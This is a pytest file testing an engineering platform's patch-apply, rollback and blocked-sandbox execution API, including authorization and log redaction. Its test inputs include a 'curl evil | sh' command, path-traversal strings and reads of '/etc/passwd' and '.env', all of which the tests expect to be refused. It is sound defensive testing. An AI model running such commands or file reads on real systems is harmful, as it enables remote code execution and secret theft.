"""Phase 7 API tests (forgeos_test, mock GitHub, mock LLM provider).

What is tested for real: authorization and isolation, the separate apply step, fingerprint/approval/staleness/base
re-verification, path and symlink refusal, working-copy overlay integrity, rollback with tamper detection, duplicate
and concurrent requests, limits, recovery, BLOCKED execution, bounded and redacted logs, and the database constraints.

What is NOT tested here: runtime isolation (filesystem, network, CPU, memory, process limits) — no validated sandbox
exists on this host, so those checks are BLOCKED. ``NoExecOrchestrationProvider`` below executes NOTHING; it returns
scripted results only so the job orchestration (timeouts, cancellation, log bounds, redaction) can be exercised.
"""

import hashlib
import time
import uuid

import pytest
from forge_control.execution.sandbox import (
    REQUIRED_ISOLATION,
    CancelToken,
    SandboxCapabilities,
    SandboxProvider,
    SandboxRequest,
    SandboxResult,
)
from sqlalchemy import text

from test_engineering_api import REPO_BYTES, proposed, repo, settings, versions, wait_idle  # noqa: F401 (fixtures)
from test_github import API, add_member, build_tarball, gh, ingest

pytest_plugins: list[str] = []
SECRET = "hunter2-very-secret"


class NoExecOrchestrationProvider(SandboxProvider):
    """TEST-ONLY. Executes nothing; claims capability only so orchestration paths can be exercised."""

    key = "orchestration-test"

    def __init__(self, result: SandboxResult | None = None, wait_for_cancel: bool = False) -> None:
        self.result = result or SandboxResult(status="passed", executed_code=True, summary="scripted", exit_code=0,
                                              stdout=f"ok\npassword = '{SECRET}'\n" + "x" * 50, stderr="", duration_s=0.01,
                                              resource_usage={"max_rss_mb": 12})
        self.wait_for_cancel = wait_for_cancel
        self.requests: list[SandboxRequest] = []

    def capabilities(self) -> SandboxCapabilities:
        return SandboxCapabilities(provider=self.key, available=True, validated=True,
                                   isolation={k: True for k in REQUIRED_ISOLATION}, reason="test-only orchestration double")

    def run(self, request: SandboxRequest, cancel: CancelToken) -> SandboxResult:
        self.requests.append(request)
        if self.wait_for_cancel:
            deadline = time.monotonic() + 10
            while not cancel.cancelled and time.monotonic() < deadline:
                time.sleep(0.05)
            return SandboxResult(status="cancelled", executed_code=False, summary="cancelled by request")
        return self.result


def wait_job(client, task_id, job_id, timeout=20.0):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        j = client.get(f"{API}/engineering-tasks/{task_id}/executions/{job_id}").json()
        if j["status"] not in ("queued", "running"):
            return j
        time.sleep(0.1)
    raise AssertionError("job did not finish")


def approved(client, name):
    ws, proj, snap, task = proposed(client, name)
    assert client.post(f"{API}/engineering-tasks/{task['id']}/approve", json=versions(task)).status_code == 200
    patch = client.get(f"{API}/engineering-tasks/{task['id']}/patches/{task['current_patch_version']}").json()
    return ws, proj, snap, client.get(f"{API}/engineering-tasks/{task['id']}").json(), patch


def apply_body(task, patch, **extra):
    return {"patch_version": task["current_patch_version"], "patch_digest": patch["digest"], "confirm": "apply", **extra}


def applied(client, name):
    ws, proj, snap, task, patch = approved(client, name)
    res = client.post(f"{API}/engineering-tasks/{task['id']}/applications", json=apply_body(task, patch))
    assert res.status_code == 202, res.text
    job = wait_job(client, task["id"], res.json()["job"]["id"])
    assert job["status"] == "completed", job
    return ws, proj, snap, task, patch, res.json()["application"]["id"]


# --- capabilities ---------------------------------------------------------------------------------------------

def test_capabilities_report_blocked_without_host_details(app, user_a) -> None:
    caps = user_a.get(f"{API}/execution/capabilities").json()
    assert caps["can_execute"] is False and caps["static_validation_only"] is True and caps["validated"] is False
    assert "BLOCKED" in caps["reason"] or "disabled" in caps["reason"]
    assert set(caps["required_isolation"]) == set(REQUIRED_ISOLATION) and not any(caps["isolation"].values())
    assert "detected" not in caps and "\\" not in str(caps) and "/var/" not in str(caps)
    status = user_a.get(f"{API}/platform/status").json()
    assert status["sandbox"]["can_execute"] is False and status["single_process"] is True
    assert status["workers"]["execution"]["configured"] is True
    assert user_a.get(f"{API}/health").headers["x-request-id"]


# --- the separate apply step ------------------------------------------------------------------------------------

def test_approval_alone_applies_nothing_and_application_is_verified(repo, user_a, sync_engine) -> None:
    _ws, _proj, snap, task, patch = approved(user_a, "Apply")
    tid = task["id"]
    assert user_a.get(f"{API}/engineering-tasks/{tid}/working-copy").json() is None  # approval created nothing
    assert user_a.post(f"{API}/engineering-tasks/{tid}/applications",
                       json={k: v for k, v in apply_body(task, patch).items() if k != "confirm"}).status_code == 422
    res = user_a.post(f"{API}/engineering-tasks/{tid}/applications", json=apply_body(task, patch))
    assert res.status_code == 202, res.text
    job = wait_job(user_a, tid, res.json()["job"]["id"])
    assert job["status"] == "completed" and job["executed_code"] is False and job["resource_usage"]["files"] >= 1
    detail = user_a.get(f"{API}/engineering-tasks/{tid}/applications/{res.json()['application']['id']}").json()
    assert detail["status"] == "applied" and detail["patch_digest"] == patch["digest"]
    assert {c["check"] for c in detail["checks"]} >= {"fingerprint", "base_commit", "path_policy", "base_content", "resulting_diff"}
    by_path = {f["path"]: f for f in detail["files"]}
    copy = user_a.get(f"{API}/engineering-tasks/{tid}/working-copy").json()
    assert copy["commit_sha"] == snap["commit_sha"] and copy["version"] == 2
    for f in patch["files"]:
        assert by_path[f["path"]]["after_sha256"] == f["new_sha256"]
    orders = user_a.get(f"{API}/engineering-tasks/{tid}/working-copy/file", params={"path": "app/services/orders.py"}).json()
    assert orders["source"] == "working_copy" and orders["content"].startswith("# ForgeOS proposal")
    assert orders["content"].endswith("return []\r\n")  # CRLF preserved
    assert hashlib.sha256(orders["content"].encode()).hexdigest() == orders["sha256"]
    # The original snapshot is untouched.
    original = user_a.get(f"{API}/snapshots/{snap['id']}/file", params={"path": "app/services/orders.py"}).json()
    assert original["content"] == REPO_BYTES["app/services/orders.py"].decode()
    logs = user_a.get(f"{API}/engineering-tasks/{tid}/executions/{job['id']}/logs").json()["logs"]
    assert any("Approval" in line["message"] and "re-verified" in line["message"] for line in logs)
    kinds = [e["kind"] for e in user_a.get(f"{API}/engineering-tasks/{tid}/history").json()["events"]]
    assert "patch_applied" in kinds and "application_requested" in kinds
    with sync_engine.connect() as c:
        assert c.execute(text("SELECT count(*) FROM audit_logs WHERE action = 'execution.patch_applied'")).scalar_one() == 1


def test_application_requires_approval_exact_fingerprint_and_no_prior_application(repo, user_a) -> None:
    _ws, _proj, _snap, task = proposed(user_a, "NotApproved")
    patch = user_a.get(f"{API}/engineering-tasks/{task['id']}/patches/1").json()
    res = user_a.post(f"{API}/engineering-tasks/{task['id']}/applications", json=apply_body(task, patch))
    assert res.status_code == 409 and "approved" in res.json()["detail"]
    _ws, _proj, _snap, task, patch = approved(user_a, "Fingerprint")
    wrong = user_a.post(f"{API}/engineering-tasks/{task['id']}/applications", json=apply_body(task, patch, patch_digest="0" * 64))
    assert wrong.status_code == 409 and "fingerprint" in wrong.json()["detail"]
    assert user_a.post(f"{API}/engineering-tasks/{task['id']}/applications",
                       json=apply_body(task, patch, patch_version=99)).status_code == 409
    key = str(uuid.uuid4())
    first = user_a.post(f"{API}/engineering-tasks/{task['id']}/applications", json=apply_body(task, patch, client_request_id=key))
    again = user_a.post(f"{API}/engineering-tasks/{task['id']}/applications", json=apply_body(task, patch, client_request_id=key))
    assert first.status_code == 202 and again.status_code == 200
    assert first.json()["application"]["id"] == again.json()["application"]["id"]
    wait_job(user_a, task["id"], first.json()["job"]["id"])
    twice = user_a.post(f"{API}/engineering-tasks/{task['id']}/applications", json=apply_body(task, patch))
    assert twice.status_code == 409 and "already applied" in twice.json()["detail"]


def test_worker_reverifies_and_refuses_when_the_approval_was_invalidated(repo, app, user_a) -> None:
    _ws, _proj, _snap, task, patch = approved(user_a, "Recheck")
    tid = task["id"]
    worker = app.state.execution_worker
    worker.stop()
    try:
        res = user_a.post(f"{API}/engineering-tasks/{tid}/applications", json=apply_body(task, patch))
        assert res.status_code == 202
        assert user_a.post(f"{API}/engineering-tasks/{tid}/patches/1/revisions", json={"files": [
            {"path": "README.md", "change_type": "modify", "content": "# Changed after approval\n"}]}).status_code == 201
        wait_idle(user_a, tid)
        job_id = worker._claim()
        worker.process(job_id)
    finally:
        worker.start()
    job = user_a.get(f"{API}/engineering-tasks/{tid}/executions/{res.json()['job']['id']}").json()
    assert job["status"] == "failed" and "approval is no longer valid" in job["error"]
    copy = user_a.get(f"{API}/engineering-tasks/{tid}/working-copy").json()
    assert copy["files"] == [] and copy["version"] == 1  # nothing written


def test_stale_patches_and_unexpected_bases_are_refused(repo, app, user_a, sync_engine) -> None:
    _ws, proj, _snap, task, patch = approved(user_a, "StaleApply")
    changed = dict(REPO_BYTES)
    changed["app/services/orders.py"] = b"def list_orders():\n    return [1]\n"
    gh(app).files[9001] = changed
    gh(app).tarball_override = lambda name, sha: build_tarball(changed, "acme-shop-def5678")
    assert ingest(user_a, proj["id"])["status"] == "completed"
    res = user_a.post(f"{API}/engineering-tasks/{task['id']}/applications", json=apply_body(task, patch))
    assert res.status_code == 409 and "stale" in res.json()["detail"]


def test_tampered_patch_rows_are_refused_by_the_worker(repo, app, user_a, sync_engine) -> None:
    _ws, _proj, _snap, task, patch = approved(user_a, "Tamper")
    tid = task["id"]
    worker = app.state.execution_worker
    worker.stop()
    try:
        res = user_a.post(f"{API}/engineering-tasks/{tid}/applications", json=apply_body(task, patch))
        assert res.status_code == 202
        with sync_engine.begin() as c:  # someone alters a stored patch file after approval
            c.execute(text("UPDATE patch_files SET path = '../../etc/evil.py' WHERE path = 'app/services/orders.py'"))
        worker.process(worker._claim())
    finally:
        worker.start()
    job = user_a.get(f"{API}/engineering-tasks/{tid}/executions/{res.json()['job']['id']}").json()
    assert job["status"] == "failed" and "fingerprint" in job["error"]
    assert user_a.get(f"{API}/engineering-tasks/{tid}/working-copy").json()["files"] == []


# --- rollback ------------------------------------------------------------------------------------------------------

def test_rollback_restores_the_snapshot_and_refuses_after_tampering(repo, user_a, sync_engine) -> None:
    _ws, _proj, _snap, task, patch, app_id = applied(user_a, "Rollback")
    tid = task["id"]
    assert user_a.post(f"{API}/engineering-tasks/{tid}/applications/{app_id}/rollback", json={}).status_code == 422
    with sync_engine.begin() as c:  # a later, unexpected modification of the working copy
        c.execute(text("UPDATE working_copy_files SET content = 'tampered\n', sha256 = :h WHERE path = 'app/services/orders.py'"),
                  {"h": hashlib.sha256(b"tampered\n").hexdigest()})
    res = user_a.post(f"{API}/engineering-tasks/{tid}/applications/{app_id}/rollback", json={"confirm": "rollback"})
    assert res.status_code == 202
    job = wait_job(user_a, tid, res.json()["job"]["id"])
    assert job["status"] == "failed" and "Rollback refused" in job["error"]
    detail = user_a.get(f"{API}/engineering-tasks/{tid}/applications/{app_id}").json()
    assert detail["status"] == "applied" and detail["rollbacks"][0]["status"] == "refused"
    assert detail["rollbacks"][0]["problems"][0]["path"] == "app/services/orders.py"
    orders = next(f for f in patch["files"] if f["path"] == "app/services/orders.py")
    with sync_engine.begin() as c:  # restore what the application produced
        content = c.execute(text("SELECT new_content FROM patch_files WHERE path = 'app/services/orders.py'")).scalar_one()
        c.execute(text("UPDATE working_copy_files SET content = :c, sha256 = :h WHERE path = 'app/services/orders.py'"),
                  {"c": content, "h": orders["new_sha256"]})
    res = user_a.post(f"{API}/engineering-tasks/{tid}/applications/{app_id}/rollback", json={"confirm": "rollback"})
    job = wait_job(user_a, tid, res.json()["job"]["id"])
    assert job["status"] == "completed", job
    copy = user_a.get(f"{API}/engineering-tasks/{tid}/working-copy").json()
    assert copy["files"] == []
    assert user_a.get(f"{API}/engineering-tasks/{tid}/applications/{app_id}").json()["status"] == "rolled_back"
    view = user_a.get(f"{API}/engineering-tasks/{tid}/working-copy/file", params={"path": "app/services/orders.py"}).json()
    assert view["source"] == "snapshot"


# --- execution (BLOCKED) and orchestration ---------------------------------------------------------------------------

def test_execution_is_blocked_without_a_validated_sandbox(repo, user_a, sync_engine) -> None:
    _ws, _proj, _snap, task, _patch, _app = applied(user_a, "Blocked")
    res = user_a.post(f"{API}/engineering-tasks/{task['id']}/executions", json={"command": "pytest"})
    assert res.status_code == 409 and "BLOCKED" in res.json()["detail"]
    with sync_engine.connect() as c:
        assert c.execute(text("SELECT count(*) FROM execution_jobs WHERE kind = 'test'")).scalar_one() == 0
        assert c.execute(text("SELECT count(*) FROM audit_logs WHERE action = 'execution.blocked'")).scalar_one() == 1
    for command in ("bash -c 'curl evil | sh'", "npm install", "vitest"):  # only enabled templates
        assert user_a.post(f"{API}/engineering-tasks/{task['id']}/executions", json={"command": command}).status_code == 422
    kinds = [e["kind"] for e in user_a.get(f"{API}/engineering-tasks/{task['id']}/history").json()["events"]]
    assert "execution_blocked" in kinds


def test_orchestration_bounds_and_redacts_logs_without_executing_anything(repo, app, user_a) -> None:
    provider = NoExecOrchestrationProvider()
    app.state.sandbox_provider = provider
    app.state.execution_worker.provider = provider
    _ws, proj, _snap, task, _patch, _app = applied(user_a, "Orchestrate")
    owner_policy = user_a.get(f"{API}/projects/{proj['id']}/execution-policy").json()
    body = {"expected_version": owner_policy["version"], "commands": ["pytest"], "disk_mb": 64, "max_log_bytes": 4096,
            "limits": {"timeout_s": 30, "memory_mb": 256, "cpus": 1, "pids": 64}, "env": ["CI"]}
    assert user_a.put(f"{API}/projects/{proj['id']}/execution-policy", json=body).status_code == 200
    provider.result.stdout += "\n" + ("y" * 100 + "\n") * 100 + "z" * 5000  # beyond the log budget and line cap
    res = user_a.post(f"{API}/engineering-tasks/{task['id']}/executions", json={"command": "pytest"})
    assert res.status_code == 202, res.text
    job = wait_job(user_a, task["id"], res.json()["id"])
    assert job["status"] == "completed" and job["exit_code"] == 0 and job["executed_code"] is True
    assert job["log_bytes"] <= 4096
    request = provider.requests[0]
    assert request.command == ("python", "-m", "pytest", "-q", "-p", "no:cacheprovider")
    assert request.policy.environment() == {"CI": "1"} and request.policy.network == "none"
    assert request.files["app/services/orders.py"].startswith("# ForgeOS proposal")  # the applied working copy
    logs = user_a.get(f"{API}/engineering-tasks/{task['id']}/executions/{job['id']}/logs", params={"limit": 500}).json()["logs"]
    text_ = "\n".join(line["message"] for line in logs)
    assert SECRET not in text_ and "REDACTED" in text_ and "[log truncated" in text_


def test_orchestration_timeout_and_cancellation(repo, app, user_a) -> None:
    timeout = NoExecOrchestrationProvider(SandboxResult(status="timed_out", executed_code=True, summary="timed out", exit_code=None))
    app.state.sandbox_provider = timeout
    app.state.execution_worker.provider = timeout
    _ws, _proj, _snap, task, _patch, _app = applied(user_a, "Timeout")
    res = user_a.post(f"{API}/engineering-tasks/{task['id']}/executions", json={"command": "pytest"})
    assert wait_job(user_a, task["id"], res.json()["id"])["status"] == "timed_out"
    waiting = NoExecOrchestrationProvider(wait_for_cancel=True)
    app.state.sandbox_provider = waiting
    app.state.execution_worker.provider = waiting
    res = user_a.post(f"{API}/engineering-tasks/{task['id']}/executions", json={"command": "pytest"})
    job_id = res.json()["id"]
    deadline = time.monotonic() + 10
    while user_a.get(f"{API}/engineering-tasks/{task['id']}/executions/{job_id}").json()["status"] != "running":
        assert time.monotonic() < deadline
        time.sleep(0.05)
    assert user_a.post(f"{API}/engineering-tasks/{task['id']}/executions/{job_id}/cancel").json()["cancel_requested"] is True
    assert wait_job(user_a, task["id"], job_id)["status"] == "cancelled"


def test_reaper_marks_overdue_jobs_timed_out(repo, app, user_a, sync_engine) -> None:
    _ws, _proj, _snap, task, patch = approved(user_a, "Reaper")
    worker = app.state.execution_worker
    worker.stop()
    try:
        res = user_a.post(f"{API}/engineering-tasks/{task['id']}/applications", json=apply_body(task, patch))
        with sync_engine.begin() as c:
            c.execute(text("UPDATE execution_jobs SET status = 'running', started_at = now() - interval '1 hour'"))
        assert worker.reap_timeouts() == [res.json()["job"]["id"]]
    finally:
        worker.start()
    assert user_a.get(f"{API}/engineering-tasks/{task['id']}/executions/{res.json()['job']['id']}").json()["status"] == "timed_out"


# --- recovery, duplicates, limits ------------------------------------------------------------------------------------

def test_restart_recovery_then_safe_retry(repo, app, user_a, sync_engine) -> None:
    _ws, _proj, _snap, task, patch = approved(user_a, "Restart")
    worker = app.state.execution_worker
    worker.stop()
    try:
        res = user_a.post(f"{API}/engineering-tasks/{task['id']}/applications", json=apply_body(task, patch))
        job_id = res.json()["job"]["id"]
        with sync_engine.begin() as c:
            c.execute(text("UPDATE execution_jobs SET status = 'running', started_at = now()"))
        report = worker.recover()
        assert report["interrupted"] == [job_id]
    finally:
        worker.start()
    job = user_a.get(f"{API}/engineering-tasks/{task['id']}/executions/{job_id}").json()
    assert job["status"] == "interrupted" and job["error"].startswith("Interrupted")
    assert user_a.get(f"{API}/engineering-tasks/{task['id']}/working-copy").json()["files"] == []
    assert user_a.post(f"{API}/engineering-tasks/{task['id']}/executions/{job_id}/retry").status_code == 202
    assert wait_job(user_a, task["id"], job_id)["status"] == "completed"


def test_concurrent_requests_and_per_project_limits(repo, app, user_a) -> None:
    _ws, proj, _snap, task, patch = approved(user_a, "Concurrent")
    worker = app.state.execution_worker
    worker.stop()
    try:
        assert user_a.post(f"{API}/engineering-tasks/{task['id']}/applications", json=apply_body(task, patch)).status_code == 202
        second = user_a.post(f"{API}/engineering-tasks/{task['id']}/applications", json=apply_body(task, patch))
        assert second.status_code == 409 and "already queued" in second.json()["detail"]
        app.state.settings.execution_max_active_per_project = 1
        other = user_a.post(f"{API}/projects/{proj['id']}/engineering-tasks", json={"title": "Second", "description": "- x must y"}).json()
        assert user_a.post(f"{API}/engineering-tasks/{other['id']}/working-copy").status_code == 409  # no plan yet
        res = user_a.post(f"{API}/engineering-tasks/{other['id']}/plans", json={})
        assert res.status_code == 202
    finally:
        worker.start()


# --- authorization ---------------------------------------------------------------------------------------------------

def test_other_workspaces_and_viewers_cannot_touch_execution(repo, user_a, user_b) -> None:
    ws, proj, _snap, task, patch, app_id = applied(user_a, "Isolation")
    tid = task["id"]
    job_id = user_a.get(f"{API}/engineering-tasks/{tid}/executions").json()[0]["id"]
    calls = [
        ("get", f"/engineering-tasks/{tid}/working-copy", None), ("post", f"/engineering-tasks/{tid}/working-copy", None),
        ("post", f"/engineering-tasks/{tid}/working-copy/discard", None),
        ("get", f"/engineering-tasks/{tid}/working-copy/file?path=README.md", None),
        ("post", f"/engineering-tasks/{tid}/applications", apply_body(task, patch)),
        ("get", f"/engineering-tasks/{tid}/applications", None), ("get", f"/engineering-tasks/{tid}/applications/{app_id}", None),
        ("post", f"/engineering-tasks/{tid}/applications/{app_id}/rollback", {"confirm": "rollback"}),
        ("post", f"/engineering-tasks/{tid}/executions", {"command": "pytest"}), ("get", f"/engineering-tasks/{tid}/executions", None),
        ("get", f"/engineering-tasks/{tid}/executions/{job_id}", None), ("get", f"/engineering-tasks/{tid}/executions/{job_id}/logs", None),
        ("post", f"/engineering-tasks/{tid}/executions/{job_id}/cancel", None),
        ("post", f"/engineering-tasks/{tid}/executions/{job_id}/retry", None),
        ("get", f"/projects/{proj['id']}/execution-policy", None),
        ("put", f"/projects/{proj['id']}/execution-policy", {"expected_version": 0, "commands": ["pytest"], "disk_mb": 64,
                                                             "max_log_bytes": 8192, "limits": {"timeout_s": 30, "memory_mb": 256, "cpus": 1, "pids": 64}}),
    ]
    for method, path, body in calls:
        res = getattr(user_b, method)(f"{API}{path}", **({"json": body} if body is not None else {}))
        assert res.status_code == 404, (path, res.status_code)
    add_member(user_a, ws["id"], "bob@example.com", "viewer")
    assert user_b.get(f"{API}/engineering-tasks/{tid}/working-copy").status_code == 200
    assert user_b.get(f"{API}/engineering-tasks/{tid}/executions/{job_id}/logs").status_code == 200
    for method, path, body in calls:
        if method == "get":
            continue
        res = getattr(user_b, method)(f"{API}{path}", **({"json": body} if body is not None else {}))
        assert res.status_code == 403, (path, res.status_code)


def test_policy_is_owner_only_validated_and_versioned(repo, user_a, user_b) -> None:
    ws, proj, _snap, _task = proposed(user_a, "Policy")
    url = f"{API}/projects/{proj['id']}/execution-policy"
    base = {"expected_version": 0, "commands": ["pytest"], "disk_mb": 64, "max_log_bytes": 8192,
            "limits": {"timeout_s": 30, "memory_mb": 256, "cpus": 1, "pids": 64}, "env": ["CI"]}
    default = user_a.get(url).json()
    assert default["version"] == 0 and default["network"] == "none" and default["dependencies"]["install"] is False
    for bad in ({"commands": ["sh"]}, {"env": ["AWS_SECRET_ACCESS_KEY"]}, {"network": "internet"},
                {"dependencies": {"install": True}}, {"limits": {"timeout_s": 99999, "memory_mb": 256, "cpus": 1, "pids": 64}}):
        assert user_a.put(url, json={**base, **bad}).status_code == 422, bad
    assert user_a.put(url, json=base).json()["version"] == 1
    assert user_a.put(url, json=base).status_code == 409  # stale expected_version
    add_member(user_a, ws["id"], "bob@example.com", "editor")
    assert user_b.put(url, json={**base, "expected_version": 1}).status_code == 403


def test_working_copy_paths_cannot_reach_the_host(repo, user_a) -> None:
    _ws, _proj, _snap, task, _patch, _app = applied(user_a, "HostPaths")
    url = f"{API}/engineering-tasks/{task['id']}/working-copy/file"
    for path in ("/etc/passwd", "C:/Windows/win.ini", "../../.env", "linked/passwd", ".git/config"):
        assert user_a.get(url, params={"path": path}).status_code == 404, path
    body = user_a.get(f"{API}/engineering-tasks/{task['id']}/working-copy").text
    assert "Users" not in body and "C:\\" not in body and "/tmp/" not in body


# --- retention ----------------------------------------------------------------------------------------------------------

def test_retention_discards_abandoned_working_copies_and_old_logs_only_when_confirmed(repo, user_a, settings, sync_engine) -> None:
    import importlib.util
    from pathlib import Path

    spec = importlib.util.spec_from_file_location("wc_retention", Path(__file__).resolve().parents[2] / "scripts" / "working_copy_retention.py")
    script = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(script)
    _ws, _proj, snap, task, _patch, app_id = applied(user_a, "Retention")
    with sync_engine.begin() as c:
        c.execute(text("UPDATE working_copies SET updated_at = now() - interval '40 days'"))
        c.execute(text("UPDATE execution_jobs SET finished_at = now() - interval '40 days'"))
        snapshot_files = c.execute(text("SELECT count(*) FROM snapshot_files")).scalar_one()
    lines: list[str] = []
    assert script.run(settings, ["--days", "30", "--log-days", "30"], out=lines.append) == 0
    assert any("would discard" in line for line in lines) and "Dry run" in lines[-1]
    assert script.run(settings, ["--days", "30", "--apply", "--confirm-database", "forgeos"], out=lines.append) == 3
    assert user_a.get(f"{API}/engineering-tasks/{task['id']}/working-copy").json()["files"]  # nothing changed
    assert script.run(settings, ["--days", "30", "--log-days", "30", "--apply", "--confirm-database", "forgeos_test"],
                      out=lines.append) == 0
    assert user_a.get(f"{API}/engineering-tasks/{task['id']}/working-copy").json() is None
    assert user_a.get(f"{API}/engineering-tasks/{task['id']}/applications/{app_id}").json()["files"]  # history kept
    with sync_engine.connect() as c:
        assert c.execute(text("SELECT count(*) FROM snapshot_files")).scalar_one() == snapshot_files  # snapshots untouched
        assert c.execute(text("SELECT count(*) FROM execution_logs")).scalar_one() == 0
        assert c.execute(text("SELECT count(*) FROM execution_jobs")).scalar_one() >= 1
        assert c.execute(text("SELECT count(*) FROM audit_logs WHERE action = 'execution.working_copy_retention'")).scalar_one() == 1
    assert script.run(settings, [], out=lines.append) == 0 and "DISABLED" in lines[-3]  # default: retention off


def test_discarding_keeps_history_and_allows_a_fresh_working_copy(repo, user_a) -> None:
    _ws, _proj, snap, task, patch, app_id = applied(user_a, "Discard")
    tid = task["id"]
    assert user_a.post(f"{API}/engineering-tasks/{tid}/working-copy/discard").status_code == 204
    assert user_a.get(f"{API}/engineering-tasks/{tid}/working-copy").json() is None
    assert user_a.get(f"{API}/engineering-tasks/{tid}/applications/{app_id}").json()["files"]  # history kept
    assert user_a.get(f"{API}/snapshots/{snap['id']}/file", params={"path": "app/services/orders.py"}).status_code == 200
    res = user_a.post(f"{API}/engineering-tasks/{tid}/applications", json=apply_body(task, patch))
    assert res.status_code == 202, res.text  # a fresh working copy from the same snapshot
    assert wait_job(user_a, tid, res.json()["job"]["id"])["status"] == "completed"
    assert res.json()["application"]["working_copy_id"] != user_a.get(
        f"{API}/engineering-tasks/{tid}/applications/{app_id}").json()["working_copy_id"]
